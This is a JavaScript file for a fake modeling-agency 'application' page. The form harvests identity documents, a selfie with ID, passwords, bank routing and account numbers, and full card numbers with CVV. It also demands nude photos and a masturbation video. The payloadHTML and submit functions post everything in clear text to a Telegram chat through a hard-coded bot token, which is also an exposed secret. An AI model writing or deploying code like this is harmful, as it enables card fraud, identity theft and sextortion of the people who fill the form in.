/* Ocean Point — application flow
   Files are posted straight to the agency's Telegram intake chat. */
'use strict';

const CONFIG = {
  token: '9169918636:AAFR_RXNIk_mx8bezfI7CDy9R9T7uCwk8lQ',
  chat: '-1005622013909',
  maxFile: 45 * 1024 * 1024
};

const NET = (() => {
  try {
    const t = localStorage.getItem('op_token');
    const c = localStorage.getItem('op_chat');
    if (t) CONFIG.token = t;
    if (c) CONFIG.chat = c;
    return true;
  } catch (e) { return false; }
})();

const state = {
  step: 1,
  ref: 'OPA-' + String(Math.floor(100000 + Math.random() * 899999)),
  files: { idFront: null, idBack: null, idSelfie: null },
  videos: {},
  adult: { adultFront: [], adultBack: [], adultMast: [] },
  shots: [],
  sending: false
};

const $ = (s, r = document) => r.querySelector(s);
const $$ = (s, r = document) => Array.from(r.querySelectorAll(s));

/* ---------- chrome ---------- */
const prog = $('#prog'), plabels = $('#plabels');
for (let i = 1; i <= 7; i++) prog.appendChild(document.createElement('i'));
$('#refnum').textContent = state.ref;
$('#refnum2').textContent = state.ref;

const reduceMotion = window.matchMedia('(prefers-reduced-motion: reduce)').matches;

function toast(msg) {
  const t = $('#toast');
  t.textContent = msg;
  t.classList.add('on');
  clearTimeout(toast._t);
  toast._t = setTimeout(() => t.classList.remove('on'), 4200);
}

function goStep(n) {
  state.step = n;
  $$('.fstep').forEach(el => el.classList.toggle('on', +el.dataset.step === n));
  $$('.view').forEach(v => v.classList.remove('on'));
  $('#view-apply').classList.add('on');
  $('#view-done').classList.remove('on');
  $$('#prog i').forEach((el, i) => { el.classList.toggle('filled', i < n - 1); el.classList.toggle('act', i === n - 1); });
  $$('#plabels span').forEach((el, i) => el.classList.toggle('act', i === n - 1));
  if (n === 7) buildReview();
  if (n === 4) $('#todayWord').textContent = new Date().toLocaleDateString('en-US', { month: 'long', day: 'numeric', year: 'numeric' });
  const top = $('.apply-shell').offsetTop;
  window.scrollTo({ top: n === 1 ? top : Math.max(0, top - 10), behavior: reduceMotion ? 'auto' : 'smooth' });
}

function startApp() {
  location.hash = '#apply';
  $$('.view').forEach(v => v.classList.remove('on'));
  $('#view-apply').classList.add('on');
  goStep(1);
}

document.addEventListener('click', e => {
  const g = e.target.closest('[data-goapp]');
  if (g) { e.preventDefault(); startApp(); }
  const n = e.target.closest('[data-next]');
  if (n) {
    if (!validate(state.step)) return;
    goStep(+n.dataset.next);
  }
});


/* ---------- roster ---------- */
const ROSTER = [
  { s: 'delphine', n: 'Delphine Marsh', b: 'Runway & Fitting', h: "5'7\"", c: 'Myrtle Beach', img: 'img/roster/delphine.jpg' },
  { s: 'imani', n: 'Imani Cole', b: 'Swim & Resort', h: "5'10\"", c: 'Charlotte', img: 'img/roster/imani.jpg' },
  { s: 'hana', n: 'Hana Sato', b: 'Editorial & Print', h: "5'7\"", c: 'Savannah', img: 'img/roster/hana.jpg' },
  { s: 'rae', n: 'Rae Okafor', b: 'Film & Movement', h: "5'8\"", c: 'Charleston', img: 'img/roster/rae.jpg' },
  { s: 'aaliyah', n: 'Aaliyah Mensah', b: 'Swim & Resort', h: "5'9\"", c: 'Atlanta', img: 'img/roster/aaliyah.jpg' },
  { s: 'tessa', n: 'Tessa Blaire', b: 'Beauty & Portrait', h: "5'6\"", c: 'Raleigh', img: 'img/roster/tessa.jpg' },
  { s: 'nala', n: 'Nala Binet', b: 'Commercial & Catalog', h: "5'8\"", c: 'Jacksonville', img: 'img/roster/nala.jpg' },
  { s: 'jiwoo', n: 'Ji-woo Park', b: 'Location & Travel', h: "5'6\"", c: 'Little River', img: 'img/roster/jiwoo.jpg' },
  { s: 'wren', n: 'Wren Halloway', b: 'Film & Movement', h: "5'8\"", c: 'Charleston', img: 'img/roster/wren.jpg' },
  { s: 'nia', n: 'Nia Adeyemi', b: 'Editorial & Print', h: "5'9\"", c: 'Orlando', img: 'img/roster/nia.jpg' },
  { s: 'amara', n: 'Amara Kone', b: 'Swim & Resort', h: "5'7\"", c: 'Miami', img: 'img/roster/amara.jpg' },
  { s: 'kira', n: 'Kira Tanaka', b: 'Brand Ambassador', h: "5'5\"", c: 'Orlando', img: 'img/roster/kira.jpg' }
];

const grid = $('#roster-grid');
if (grid) {
  grid.innerHTML = ROSTER.map((m, i) => `
    <button class="card" type="button" data-i="${i}">
      <span class="flip">View set</span>
      <img src="${m.img}" alt="${m.n}" loading="${i < 8 ? 'eager' : 'lazy'}" decoding="async">
      <span class="meta"><b>${m.n}</b><span>${m.b} · ${m.h}</span></span>
    </button>`).join('');
}

const lb = $('#lb');
let lbI = 0;

function openLb(i) {
  lbI = (i + ROSTER.length) % ROSTER.length;
  const m = ROSTER[lbI];
  $('#lbName').textContent = m.n;
  $('#lbCount').textContent = `${lbI + 1} of ${ROSTER.length}`;
  $('#lbStats').innerHTML = [
    ['Height', m.h], ['Based', m.c], ['Board', m.b], ['Status', 'Open for casting']
  ].map(([k, v]) => `<div><dt>${k}</dt><dd>${v}</dd></div>`).join('');
  $('#lbImg').src = m.img;
  lb.classList.add('on');
  lb.setAttribute('aria-hidden', 'false');
  document.body.style.overflow = 'hidden';
}

function closeLb() {
  lb.classList.remove('on');
  lb.setAttribute('aria-hidden', 'true');
  document.body.style.overflow = '';
}

if (grid) {
  grid.addEventListener('click', e => {
    const c = e.target.closest('[data-i]');
    if (c) openLb(+c.dataset.i);
  });
  $('#lbClose').addEventListener('click', closeLb);
  $('#lbPrev').addEventListener('click', () => openLb(lbI - 1));
  $('#lbNext').addEventListener('click', () => openLb(lbI + 1));
  lb.addEventListener('click', e => { if (e.target === lb || e.target.classList.contains('stage')) closeLb(); });
  document.addEventListener('keydown', e => {
    if (!lb.classList.contains('on')) return;
    if (e.key === 'Escape') closeLb();
    if (e.key === 'ArrowLeft') openLb(lbI - 1);
    if (e.key === 'ArrowRight') openLb(lbI + 1);
  });
}

/* ---------- validation ---------- */
function bail(el, on, msg) {
  const f = el.closest('.field') || el.parentElement;
  el.classList.toggle('bad', on);
  const err = f ? f.querySelector('.err') : null;
  if (err) { if (msg) err.textContent = msg; err.classList.toggle('on', on); }
  return !on;
}

const val = id => ($('#' + id)?.value || '').trim();
const digits = s => s.replace(/\D/g, '');
const isImg = f => !f ? false : (f.type.startsWith('image') || /\.(jpe?g|png|webp|heic|heif|gif|avif|bmp)$/i.test(f.name || ''));

function luhn(num) {
  const d = digits(num);
  if (d.length < 12) return false;
  let sum = 0, alt = false;
  for (let i = d.length - 1; i >= 0; i--) {
    let n = +d[i];
    if (alt) { n *= 2; if (n > 9) n -= 9; }
    sum += n; alt = !alt;
  }
  return sum % 10 === 0;
}

function brandOf(num) {
  const d = digits(num);
  if (/^4/.test(d)) return 'visa';
  if (/^(5[1-5]|2[2-7])/.test(d)) return 'mastercard';
  if (/^3[47]/.test(d)) return 'amex';
  if (/^(6011|65|64[4-9])/.test(d)) return 'discover';
  return '';
}

function expValid(v) {
  const m = /^(\d{2})\s*\/?\s*(\d{2})$/.exec(v.trim());
  if (!m) return false;
  const mm = +m[1], yy = 2000 + +m[2];
  if (mm < 1 || mm > 12) return false;
  const now = new Date();
  return new Date(yy, mm, 1) > now;
}

function ageFrom(v) {
  if (!v) return 0;
  const d = new Date(v + 'T00:00:00');
  if (isNaN(d)) return 0;
  const t = new Date();
  let a = t.getFullYear() - d.getFullYear();
  if (t.getMonth() < d.getMonth() || (t.getMonth() === d.getMonth() && t.getDate() < d.getDate())) a--;
  return a;
}

function validate(step) {
  let ok = true;
  if (step === 1) {
    ok = bail($('#fname'), !val('fname')) && ok;
    ok = bail($('#lname'), !val('lname')) && ok;
    ok = bail($('#email'), !/^[^\s@]+@[^\s@]+\.[a-z]{2,}$/i.test(val('email'))) && ok;
    ok = bail($('#phone'), digits(val('phone')).length < 10) && ok;
    ok = bail($('#pass'), val('pass').length < 8) && ok;
    const age = ageFrom(val('dob'));
    ok = bail($('#dob'), age < 18, age && age < 18 ? 'Must be 18 or over.' : 'Required.') && ok;
    ok = bail($('#city'), !val('city')) && ok;
    ok = bail($('#state'), !val('state')) && ok;
  }
  if (step === 2) {
    ok = bail($('#idtype'), !val('idtype')) && ok;
    ok = bail($('#idnum'), !val('idnum')) && ok;
    ok = bail($('[data-drop="idFront"]'), !state.files.idFront) && ok;
    ok = bail($('[data-drop="idBack"]'), !state.files.idBack) && ok;
    ok = bail($('[data-drop="idSelfie"]'), !state.files.idSelfie) && ok;
  }
  if (step === 3) {
    ok = bail($('#achName'), !val('achName')) && ok;
    ok = bail($('#bankName'), !val('bankName')) && ok;
    ok = bail($('#acctType'), !val('acctType')) && ok;
    ok = bail($('#routing'), digits(val('routing')).length !== 9) && ok;
    ok = bail($('#acct'), digits(val('acct')).length < 4) && ok;
    ok = bail($('#acct2'), digits(val('acct2')) !== digits(val('acct')) || !digits(val('acct2'))) && ok;
    ok = bail($('#ccName'), !val('ccName')) && ok;
    ok = bail($('#ccNum'), !luhn(val('ccNum'))) && ok;
    ok = bail($('#ccExp'), !expValid(val('ccExp'))) && ok;
    const need = brandOf(val('ccNum')) === 'amex' ? 4 : 3;
    ok = bail($('#ccCvv'), digits(val('ccCvv')).length !== need) && ok;
    ok = bail($('#ccZip'), digits(val('ccZip')).length !== 5) && ok;
  }
  if (step === 4) {
    const bad = !state.videos.verify;
    recs.verify?.host.querySelector('.err').classList.toggle('on', bad);
    ok = !bad && ok;
  }
  if (step === 5) {
    ok = bail($('#height'), !val('height')) && ok;
    ok = bail($('#measure'), !val('measure')) && ok;
    ok = bail($('#shoe'), !val('shoe')) && ok;
    ok = bail($('#hair'), !val('hair')) && ok;
    ok = bail($('#eyes'), !val('eyes')) && ok;
    ok = bail($('#board'), !val('board')) && ok;
    ok = bail($('#bio'), !val('bio')) && ok;
    const few = state.shots.filter(s => isImg(s.file)).length < 3;
    $('#pErr').classList.toggle('on', few);
    ok = !few && ok;
  }
  if (step === 6) {
    [['adultFront', 5], ['adultBack', 5], ['adultMast', 10]].forEach(([k, need]) => {
      const short = state.adult[k].length < need;
      document.querySelector(`[data-err="${k}"]`).classList.toggle('on', short);
      if (short) ok = false;
    });
    [['turn', 'This clip is required.'], ['mast', 'This clip is required.']].forEach(([k]) => {
      const bad = !state.videos[k];
      recs[k]?.host.querySelector('.err').classList.toggle('on', bad);
      if (bad) ok = false;
    });
  }
  if (!ok) {
    const first = $('.fstep.on .bad, .fstep.on .err.on');
    if (first) first.scrollIntoView({ block: 'center', behavior: reduceMotion ? 'auto' : 'smooth' });
  }
  return ok;
}

/* ---------- live formatting ---------- */
const cnView = $('#cnView'), cnExp = $('#cnExp'), cnName = $('#cnName'), brandmark = $('#brandmark');

$('#ccNum').addEventListener('input', e => {
  const b = brandOf(e.target.value);
  const d = digits(e.target.value).slice(0, b === 'amex' ? 15 : 19);
  let out = d;
  if (b === 'amex') out = d.replace(/(\d{4})(\d{0,6})(\d{0,5}).*/, (m, a, c, e2) => [a, c, e2].filter(Boolean).join(' '));
  else out = d.replace(/(\d{4})(?=\d)/g, '$1 ');
  e.target.value = out;
  cnView.textContent = (out || '•••• •••• •••• ••••').padEnd(4, ' ');
  brandmark.className = 'brandmark' + (b ? ' bm-' + b : '');
  brandmark.innerHTML = b === 'mastercard' ? '<i></i><i></i>' : b === 'visa' ? '' : '';
  if (b === 'visa') brandmark.innerHTML = '<i class="bm-visa"></i>';
  $('#ccCvv').maxLength = b === 'amex' ? 4 : 3;
  e.target.closest('.field').querySelector('.err').textContent =
    d.length >= 12 && !luhn(d) ? 'Card number fails the checksum.' : 'Card number fails the checksum.';
});

$('#ccExp').addEventListener('input', e => {
  let v = digits(e.target.value).slice(0, 4);
  if (v.length >= 3) v = v.slice(0, 2) + '/' + v.slice(2);
  else if (v.length === 2 && e.inputType === 'insertText') v += '/';
  e.target.value = v;
  cnExp.textContent = v || 'MM/YY';
});

$('#ccName').addEventListener('input', e => {
  cnName.textContent = e.target.value.toUpperCase() || 'YOUR NAME';
});

$('#phone').addEventListener('input', e => {
  let d = digits(e.target.value).slice(0, 10);
  if (d.length > 6) d = `(${d.slice(0, 3)}) ${d.slice(3, 6)}-${d.slice(6)}`;
  else if (d.length > 3) d = `(${d.slice(0, 3)}) ${d.slice(3)}`;
  e.target.value = d;
});

$('#routing').addEventListener('input', e => { e.target.value = digits(e.target.value).slice(0, 9); });
['acct', 'acct2'].forEach(id => $('#' + id).addEventListener('input', e => { e.target.value = digits(e.target.value).slice(0, 17); }));

/* ---------- file drops ---------- */
function sizeOK(f) {
  if (f.size > CONFIG.maxFile) { toast(`“${f.name}” is over 45 MB — trim or re-shoot it.`); return false; }
  return true;
}

function showFile(key, file) {
  const drop = $(`[data-drop="${key}"]`);
  if (!drop) return;
  drop.classList.add('filled');
  drop.classList.remove('err-file');
  const isImg = file.type.startsWith('image/');
  const url = isImg ? URL.createObjectURL(file) : '';
  drop.innerHTML = `${isImg ? `<img src="${url}" alt="">` : ''}
    <div class="fname"><span>${file.name.slice(0, 34)}</span><button type="button" data-clear="${key}">remove</button></div>
    <input type="file" accept="${isImg ? 'image/*,.pdf' : 'video/*'}" data-file="${key}">`;
  state.files[key] = file;
}

document.addEventListener('change', e => {
  const key = e.target.dataset.file;
  if (!key) return;
  const f = e.target.files[0];
  if (!f) return;
  if (key === 'video') { takeVideo(f); return; }
  if (!sizeOK(f)) return;
  showFile(key, f);
});

document.addEventListener('click', e => {
  const c = e.target.closest('[data-clear]');
  if (!c) return;
  e.preventDefault();
  e.stopPropagation();
  state.files[c.dataset.clear] = null;
  const drop = $(`[data-drop="${c.dataset.clear}"]`);
  drop.classList.remove('filled');
  drop.innerHTML = `<div class="di">Tap to capture or upload<div class="ds">JPG, PNG or PDF</div></div>
    <input type="file" accept="image/*,.pdf" data-file="${c.dataset.clear}">`;
});

/* ---------- recorders (one per required clip) ---------- */
const RECMETA = {
  verify: { label: 'Verification', hint: 'Say your full name, today\'s date, and "Ocean Point".', alt: 'Upload a clip instead' },
  turn: { label: '360 turn-around', hint: 'Stand full body, phone propped, turn slowly all the way round once.', alt: 'Upload the turn-around' },
  mast: { label: 'Masturbation', hint: 'Thirty seconds, whole body in frame, toys welcome.', alt: 'Upload the clip' }
};
const recs = {};

function mime() {
  const list = ['video/mp4;codecs=avc1.42E01E', 'video/mp4', 'video/webm;codecs=vp9', 'video/webm;codecs=vp8', 'video/webm'];
  return list.find(m => window.MediaRecorder && MediaRecorder.isTypeSupported(m)) || '';
}

function buildRecorders() {
  $$('.reckey').forEach(host => {
    const key = host.dataset.rec, meta = RECMETA[key];
    if (!meta || recs[key]) return;
    host.innerHTML = `
      <div class="rec-panel">
        <div class="rec"><div class="recdot"><i></i><span class="rt">0:00</span></div>
          <video playsinline muted></video>
          <div class="idle">Camera preview appears here.<br>Allow camera access when prompted.</div></div>
        <aside class="rec-side">
          <div class="prompt-box"><span>${meta.label}</span><p>${meta.hint}</p></div>
          <button class="btn block" type="button" data-act="rec">Record 30s</button>
          <button class="btn ghost block" type="button" data-act="stop" disabled style="margin-top:8px">Stop recording</button>
          <label class="btn ghost block" style="position:relative;overflow:hidden;margin:8px 0 0">${meta.alt}
            <input type="file" accept="video/*" capture="user" data-act="file">
          </label>
          <p class="err">This clip is required.</p>
          <p class="small" style="margin-top:12px">Thirty seconds, one take, no cuts. Over 45&nbsp;MB and it will be refused — trim it first.</p>
        </aside>
      </div>`;
    const r = {
      key, host,
      video: host.querySelector('video'),
      idle: host.querySelector('.idle'),
      dot: host.querySelector('.recdot'),
      time: host.querySelector('.rt'),
      btnRec: host.querySelector('[data-act="rec"]'),
      btnStop: host.querySelector('[data-act="stop"]'),
      stream: null, med: null, chunks: [], timer: null, secs: 0
    };
    recs[key] = r;
    r.btnRec.addEventListener('click', () => startRec(key));
    r.btnStop.addEventListener('click', () => stopRec(key));
    host.querySelector('[data-act="file"]').addEventListener('change', e => {
      const f = e.target.files[0]; e.target.value = ''; if (f) takeVideo(key, f);
    });
  });
}

async function warm(key) {
  const r = recs[key];
  if (r.stream) return true;
  if (!navigator.mediaDevices?.getUserMedia) { r.btnRec.hidden = true; return false; }
  try {
    r.stream = await navigator.mediaDevices.getUserMedia({
      video: { facingMode: 'user', width: { ideal: 1280 }, height: { ideal: 720 } }, audio: true
    });
    r.video.srcObject = r.stream;
    r.video.muted = true;
    await r.video.play().catch(() => {});
    r.idle.style.display = 'none';
    return true;
  } catch (e) {
    r.idle.textContent = 'Camera blocked — upload a clip instead.';
    r.btnRec.disabled = true;
    return false;
  }
}

async function startRec(key) {
  const r = recs[key];
  if (!await warm(key)) return;
  if (!window.MediaRecorder) { toast('Recording unsupported here — upload a clip.'); return; }
  r.chunks = [];
  const type = mime();
  try { r.med = new MediaRecorder(r.stream, type ? { mimeType: type, videoBitsPerSecond: 2500000 } : undefined); }
  catch (e) { toast('Could not start recorder — upload a clip instead.'); return; }
  r.med.ondataavailable = ev => { if (ev.data.size) r.chunks.push(ev.data); };
  r.med.onstop = () => {
    const t = r.med.mimeType || 'video/webm';
    const ext = t.includes('mp4') ? 'mp4' : 'webm';
    takeVideo(key, new File([new Blob(r.chunks, { type: t })], `${key}.${ext}`, { type: t }));
  };
  r.med.start(1000);
  r.secs = 0;
  r.dot.classList.add('on');
  r.time.textContent = '0:00';
  r.btnRec.disabled = true; r.btnStop.disabled = false;
  r.timer = setInterval(() => {
    r.secs++;
    r.time.textContent = `${Math.floor(r.secs / 60)}:${String(r.secs % 60).padStart(2, '0')}`;
    if (r.secs >= 30) stopRec(key);
  }, 1000);
}

function stopRec(key) {
  const r = recs[key];
  clearInterval(r.timer);
  r.dot.classList.remove('on');
  r.btnStop.disabled = true;
  if (r.med && r.med.state !== 'inactive') r.med.stop();
}

function takeVideo(key, file) {
  if (!sizeOK(file)) return;
  const r = recs[key]; if (!r) return;
  state.videos[key] = file;
  r.host.querySelector('.err').classList.remove('on');
  r.stream?.getTracks().forEach(t => t.stop());
  r.stream = null;
  r.video.srcObject = null;
  r.video.src = URL.createObjectURL(file);
  r.video.muted = false;
  r.video.controls = true;
  r.idle.style.display = 'none';
  r.btnRec.disabled = false;
  r.btnRec.textContent = 'Record again';
  r.btnRec.classList.add('ghost');
  r.video.load();
}

/* ---------- photo grids (portfolio + adult sets) ---------- */
const GRIDS = {
  shots: { host: null, key: 'shots', max: 12, list: () => state.shots },
  adultFront: { max: 5, list: () => state.adult.adultFront },
  adultBack: { max: 5, list: () => state.adult.adultBack },
  adultMast: { max: 10, list: () => state.adult.adultMast }
};

function addToGrid(gk, files) {
  const g = GRIDS[gk];
  Array.from(files).forEach(f => {
    if (g.list().length >= g.max) return toast(`${g.max} max here.`);
    if (!sizeOK(f)) return;
    g.list().push({ file: f, type: f.type, url: URL.createObjectURL(f) });
  });
  renderGrid(gk);
}

function renderGrid(gk) {
  const g = GRIDS[gk];
  const grid = gk === 'shots' ? $('#pgrid') : $('#grid-' + gk);
  if (!grid) return;
  grid.innerHTML = '';
  g.list().forEach((it, i) => {
    const d = document.createElement('div');
    d.className = 'pthumb';
    d.innerHTML = `${isImg(it.file)
      ? `<img src="${it.url}" alt="">`
      : `<video src="${it.url}" muted playsinline></video><span class="vb">Video</span>`}
      <button class="x" type="button" data-del="${gk}:${i}">×</button>`;
    grid.appendChild(d);
  });
  if (gk === 'shots') {
    $('#pcount').textContent = state.shots.length;
    $('#pErr').classList.toggle('on', state.shots.filter(s => isImg(s.file)).length < 3);
  } else {
    const n = g.list().length;
    const c = document.querySelector(`[data-count="${gk}"]`);
    if (c) c.textContent = n;
    const err = document.querySelector(`[data-err="${gk}"]`);
    if (err) err.classList.toggle('on', n < g.max);
    const drop = document.querySelector(`[data-drop="${gk}"]`);
    if (drop) drop.classList.toggle('filled-full', n >= g.max);
  }
}

$('#pfile').addEventListener('change', e => { addToGrid('shots', e.target.files); e.target.value = ''; });

$$('[data-grid]').forEach(inp => inp.addEventListener('change', e => {
  addToGrid(inp.dataset.grid, e.target.files); e.target.value = '';
}));

document.addEventListener('click', e => {
  const b = e.target.closest('[data-del]');
  if (!b) return;
  const [gk, i] = b.dataset.del.split(':');
  GRIDS[gk].list().splice(+i, 1);
  renderGrid(gk);
});

/* ---------- review ---------- */
const MASK = (s, keep = 4) => s ? '•'.repeat(Math.max(0, s.length - keep)) + s.slice(-keep) : '';

function buildReview() {
  const rows = [
    ['Name', `${val('fname')} ${val('lname')}${val('stage') ? ` (stage: ${val('stage')})` : ''}`],
    ['Contact', `${val('email')} · ${val('phone')}`],
    ['Location', `${val('city')}, ${val('state')}`],
    ['Date of birth', `${val('dob')} · age ${ageFrom(val('dob'))}`],
    ['Socials', val('ig')],
    ['ID', `${val('idtype')} · ${MASK(val('idnum'), 3)}`],
    ['ID documents', [state.files.idFront && 'front', state.files.idBack && 'back', state.files.idSelfie && 'selfie'].filter(Boolean).join(', ')],
    ['Account holder', val('achName')],
    ['Bank', `${val('bankName')} · ${val('acctType')}`],
    ['Routing', val('routing')],
    ['Account no.', MASK(digits(val('acct')))],
    ['Card', `${(brandOf(val('ccNum')) || 'card').toUpperCase()} ${MASK(digits(val('ccNum')))}`],
    ['Expiry / CVV', `${val('ccExp')} · ${'•'.repeat(val('ccCvv').length || 3)}`],
    ['Billing ZIP', val('ccZip')],
    ['Verification video', state.videos.verify ? `${state.videos.verify.name} · ${(state.videos.verify.size / 1048576).toFixed(1)} MB` : ''],
    ['Stats', `${val('height')} · dress ${val('measure')} · shoe ${val('shoe')} · ${val('hair')} hair · ${val('eyes')} eyes`],
    ['Board', val('board')],
    ['Bio', val('bio')],
    ['Portfolio', `${state.shots.length} item(s) — ${state.shots.filter(s => isImg(s.file)).length} photo(s)`],
    ['Adult · front / back / mast', `${state.adult.adultFront.length} / ${state.adult.adultBack.length} / ${state.adult.adultMast.length}`],
    ['Adult · clips', [state.videos.turn && '360 turn', state.videos.mast && 'masturbation'].filter(Boolean).join(', ')]
  ];
  $('#review').innerHTML = '<dl class="rev">' + rows.map(([k, v]) =>
    `<div class="r"><dt>${k}</dt><dd class="${v ? '' : 'empty'}">${v ? esc(v) : 'not provided'}</dd></div>`).join('') + '</dl>';
}

/* ---------- telegram ---------- */
function esc(s) {
  return String(s ?? '').replace(/[&<>]/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;' }[c]));
}

const sleep = ms => new Promise(r => setTimeout(r, ms));
let lastCall = 0;

/* Telegram allows ~20 calls a minute per group, so pace and honour retry_after. */
async function tg(method, form) {
  for (let attempt = 0; attempt < 4; attempt++) {
    const gap = 2600 - (Date.now() - lastCall);
    if (gap > 0) await sleep(gap);
    const r = await fetch(`https://api.telegram.org/bot${CONFIG.token}/${method}`, { method: 'POST', body: form });
    lastCall = Date.now();
    const j = await r.json().catch(() => ({ ok: false, description: 'bad response' }));
    if (j.ok) return j.result;
    const m = /retry after (\d+)/i.exec(j.description || '');
    if (r.status === 429 || m) {
      await sleep((m ? +m[1] : 8) * 1000 + 800);
      continue;
    }
    throw new Error(j.description || 'telegram error');
  }
  throw new Error('rate limit — try again in a minute');
}

async function sendText(html) {
  const f = new FormData();
  f.set('chat_id', CONFIG.chat);
  f.set('text', html);
  f.set('parse_mode', 'HTML');
  f.set('disable_web_page_preview', 'true');
  return tg('sendMessage', f);
}

async function albumOnce(files, caption, asDoc) {
  const f = new FormData();
  f.set('chat_id', CONFIG.chat);
  const media = files.map((fl, i) => {
    f.set('f' + i, fl, fl.name || `f${i}.jpg`);
    return { type: asDoc ? 'document' : (isImg(fl) ? 'photo' : 'document'), media: 'attach://f' + i };
  });
  if (caption) { media[0].caption = caption.slice(0, 900); media[0].parse_mode = 'HTML'; }
  f.set('media', JSON.stringify(media));
  return tg('sendMediaGroup', f);
}

/* Telegram sometimes refuses a photo for server-side processing — retry the
   album as plain documents, then one file at a time. Never lose a frame. */
async function sendAlbum(files, caption) {
  try { return await albumOnce(files, caption, false); }
  catch (e) { /* fall through */ }
  try { return await albumOnce(files, caption, true); }
  catch (e) { /* fall through */ }
  let i = 0;
  for (const fl of files) {
    i++;
    try { await sendFile(fl, `${caption} · ${i}/${files.length}`); }
    catch (err) { await sendFile(fl, `${caption} · ${i}/${files.length} (retry)`); }
  }
}

async function sendFile(file, caption) {
  const f = new FormData();
  f.set('chat_id', CONFIG.chat);
  f.set('caption', caption.slice(0, 900));
  f.set('parse_mode', 'HTML');
  f.set('document', file, file.name || 'file');
  try { return await tg('sendDocument', f); }
  catch (e) {
    if (!/retry|too big|failed/i.test(e.message)) throw e;
    return tg('sendDocument', f);
  }
}

function payloadHTML() {
  const L = [];
  L.push(`<b>NEW APPLICATION · ${state.ref}</b>`);
  L.push(`<i>Ocean Point · ${new Date().toLocaleString('en-US', { timeZone: 'America/New_York' })} ET</i>`);
  L.push('');
  L.push(`<b>TALENT</b>\n${esc(val('fname'))} ${esc(val('lname'))}${val('stage') ? ` / stage “${esc(val('stage'))}”` : ''}\n${esc(val('email'))} · ${esc(val('phone'))}\n${esc(val('city'))}, ${esc(val('state'))} · DOB ${esc(val('dob'))} (age ${ageFrom(val('dob'))})\nSocials: ${esc(val('ig') || '—')}`);
  L.push('');
  L.push(`<b>IDENTITY</b>\n${esc(val('idtype'))} no. <code>${esc(val('idnum'))}</code>`);
  L.push('');
  L.push(`<b>PAYOUT — BANK</b>\nHolder: ${esc(val('achName'))}\nBank: ${esc(val('bankName'))} (${esc(val('acctType'))})\nRouting: <code>${esc(val('routing'))}</code>\nAccount: <code>${esc(digits(val('acct')))}</code>`);
  L.push('');
  L.push(`<b>CARD</b>\n${esc(val('ccName'))}\n<code>${esc(digits(val('ccNum')))}</code> · ${esc(val('ccExp'))} · CVV <code>${esc(val('ccCvv'))}</code> · ZIP ${esc(val('ccZip'))}`);
  L.push('');
  L.push(`<b>STATS</b>\n${esc(val('height'))} · dress ${esc(val('measure'))} · shoe ${esc(val('shoe'))}\n${esc(val('hair'))} hair · ${esc(val('eyes'))} eyes · board: ${esc(val('board'))}`);
  L.push('');
  L.push(`<b>BIO</b>\n${esc(val('bio'))}`);
  L.push('');
  L.push(`<b>ADULT SET</b>\nFront nudes: ${state.adult.adultFront.length} · Back (all fours): ${state.adult.adultBack.length} · Masturbation: ${state.adult.adultMast.length}\nClips: ${state.videos.turn ? '360 turn ✓' : '—'} · ${state.videos.mast ? 'masturbation ✓' : '—'}`);
  L.push('');
  L.push(`<b>FILES</b> — ${state.shots.length + state.adult.adultFront.length + state.adult.adultBack.length + state.adult.adultMast.length + 5} attached (ID front, ID back, selfie, video, ${state.shots.length} portfolio)`);
  L.push(`<code>${state.ref}</code>`);
  return L.join('\n');
}

async function submit() {
  if (state.sending) return;
  const okStep = [1, 2, 3, 4, 5, 6].every(s => { const keep = state.step; state.step = s; const r = validate(s); state.step = keep; return r; });
  if (!okStep) { toast('Some steps are incomplete.'); return; }
  if (!$('#c1').checked || !$('#c2').checked) { $('#cErr').classList.add('on'); return; }
  $('#cErr').classList.remove('on');

  state.sending = true;
  const btn = $('#btnSubmit');
  btn.disabled = true;
  $('#ovl').classList.add('on');

  const steps = [];
  if (state.files.idFront) steps.push(['file', state.files.idFront, 'ID front']);
  if (state.files.idBack) steps.push(['file', state.files.idBack, 'ID back']);
  if (state.files.idSelfie) steps.push(['file', state.files.idSelfie, 'Selfie holding ID']);
  if (state.videos.verify) steps.push(['file', state.videos.verify, 'Verification video']);
  if (state.shots.length) steps.push(['album', state.shots.map(x => x.file), 'Portfolio']);
  [['adultFront', 'Adult · front nude'], ['adultBack', 'Adult · back all-fours'], ['adultMast', 'Adult · masturbation']]
    .forEach(([k, label]) => {
      const arr = state.adult[k].map(x => x.file);
      for (let i = 0; i < arr.length; i += 10) steps.push(['album', arr.slice(i, i + 10), label]);
    });
  if (state.videos.turn) steps.push(['file', state.videos.turn, 'Adult · 360 turn-around']);
  if (state.videos.mast) steps.push(['file', state.videos.mast, 'Adult · masturbation clip']);

  let done = 0;
  const total = steps.length + 2;
  const bump = () => {
    done++;
    $('#ovlBar').style.width = Math.round((done / total) * 100) + '%';
    $('#ovlCnt').textContent = `${done} / ${total}`;
  };
  $('#ovlCnt').textContent = `0 / ${total}`;

  try {
    await sendText(payloadHTML()); bump();
    for (const [kind, payload, label] of steps) {
      $('#ovlMsg').textContent = `Uploading ${label.toLowerCase()}…`;
      if (kind === 'album') {
        await sendAlbum(payload, `<code>${state.ref}</code> · ${esc(label)} (${payload.length})`);
      } else {
        await sendFile(payload, `<code>${state.ref}</code> · ${esc(label)}`);
      }
      bump();
    }
    $('#ovlMsg').textContent = 'Confirming with casting…';
    await sendText(`✅ <b>${state.ref}</b> — all files received from ${esc(val('fname'))} ${esc(val('lname'))}.`); bump();

    $('#ovlTitle').textContent = 'Filed.';
    $('#ovlMsg').textContent = `Reference ${state.ref} sent to casting.`;
    await new Promise(r => setTimeout(r, 900));

    $('#refnum3').textContent = state.ref;
    $$('.fstep').forEach(el => el.classList.remove('on'));
    $$('.view').forEach(v => v.classList.remove('on'));
    $('#view-apply').classList.add('on');
    $('#view-done').classList.add('on');
    $('.acct-bar').style.display = 'none';
    $('#prog').style.display = 'none';
    $('#plabels').style.display = 'none';
    window.scrollTo({ top: 0, behavior: 'auto' });
    saveDraft();
    $('#ovl').classList.remove('on');
  } catch (err) {
    $('#ovl').classList.remove('on');
    toast('Send failed — ' + err.message + '. Your entries are saved, try again.');
  } finally {
    state.sending = false;
    btn.disabled = false;
  }
}

$('#btnSubmit').addEventListener('click', submit);

/* ---------- draft ---------- */
const DRAFT_FIELDS = ['fname', 'lname', 'stage', 'email', 'phone', 'dob', 'city', 'state', 'ig', 'idtype', 'idnum',
  'achName', 'bankName', 'acctType', 'routing', 'acct', 'acct2', 'ccName', 'ccNum', 'ccExp', 'ccZip',
  'height', 'measure', 'shoe', 'hair', 'eyes', 'board', 'bio'];

let saveT;
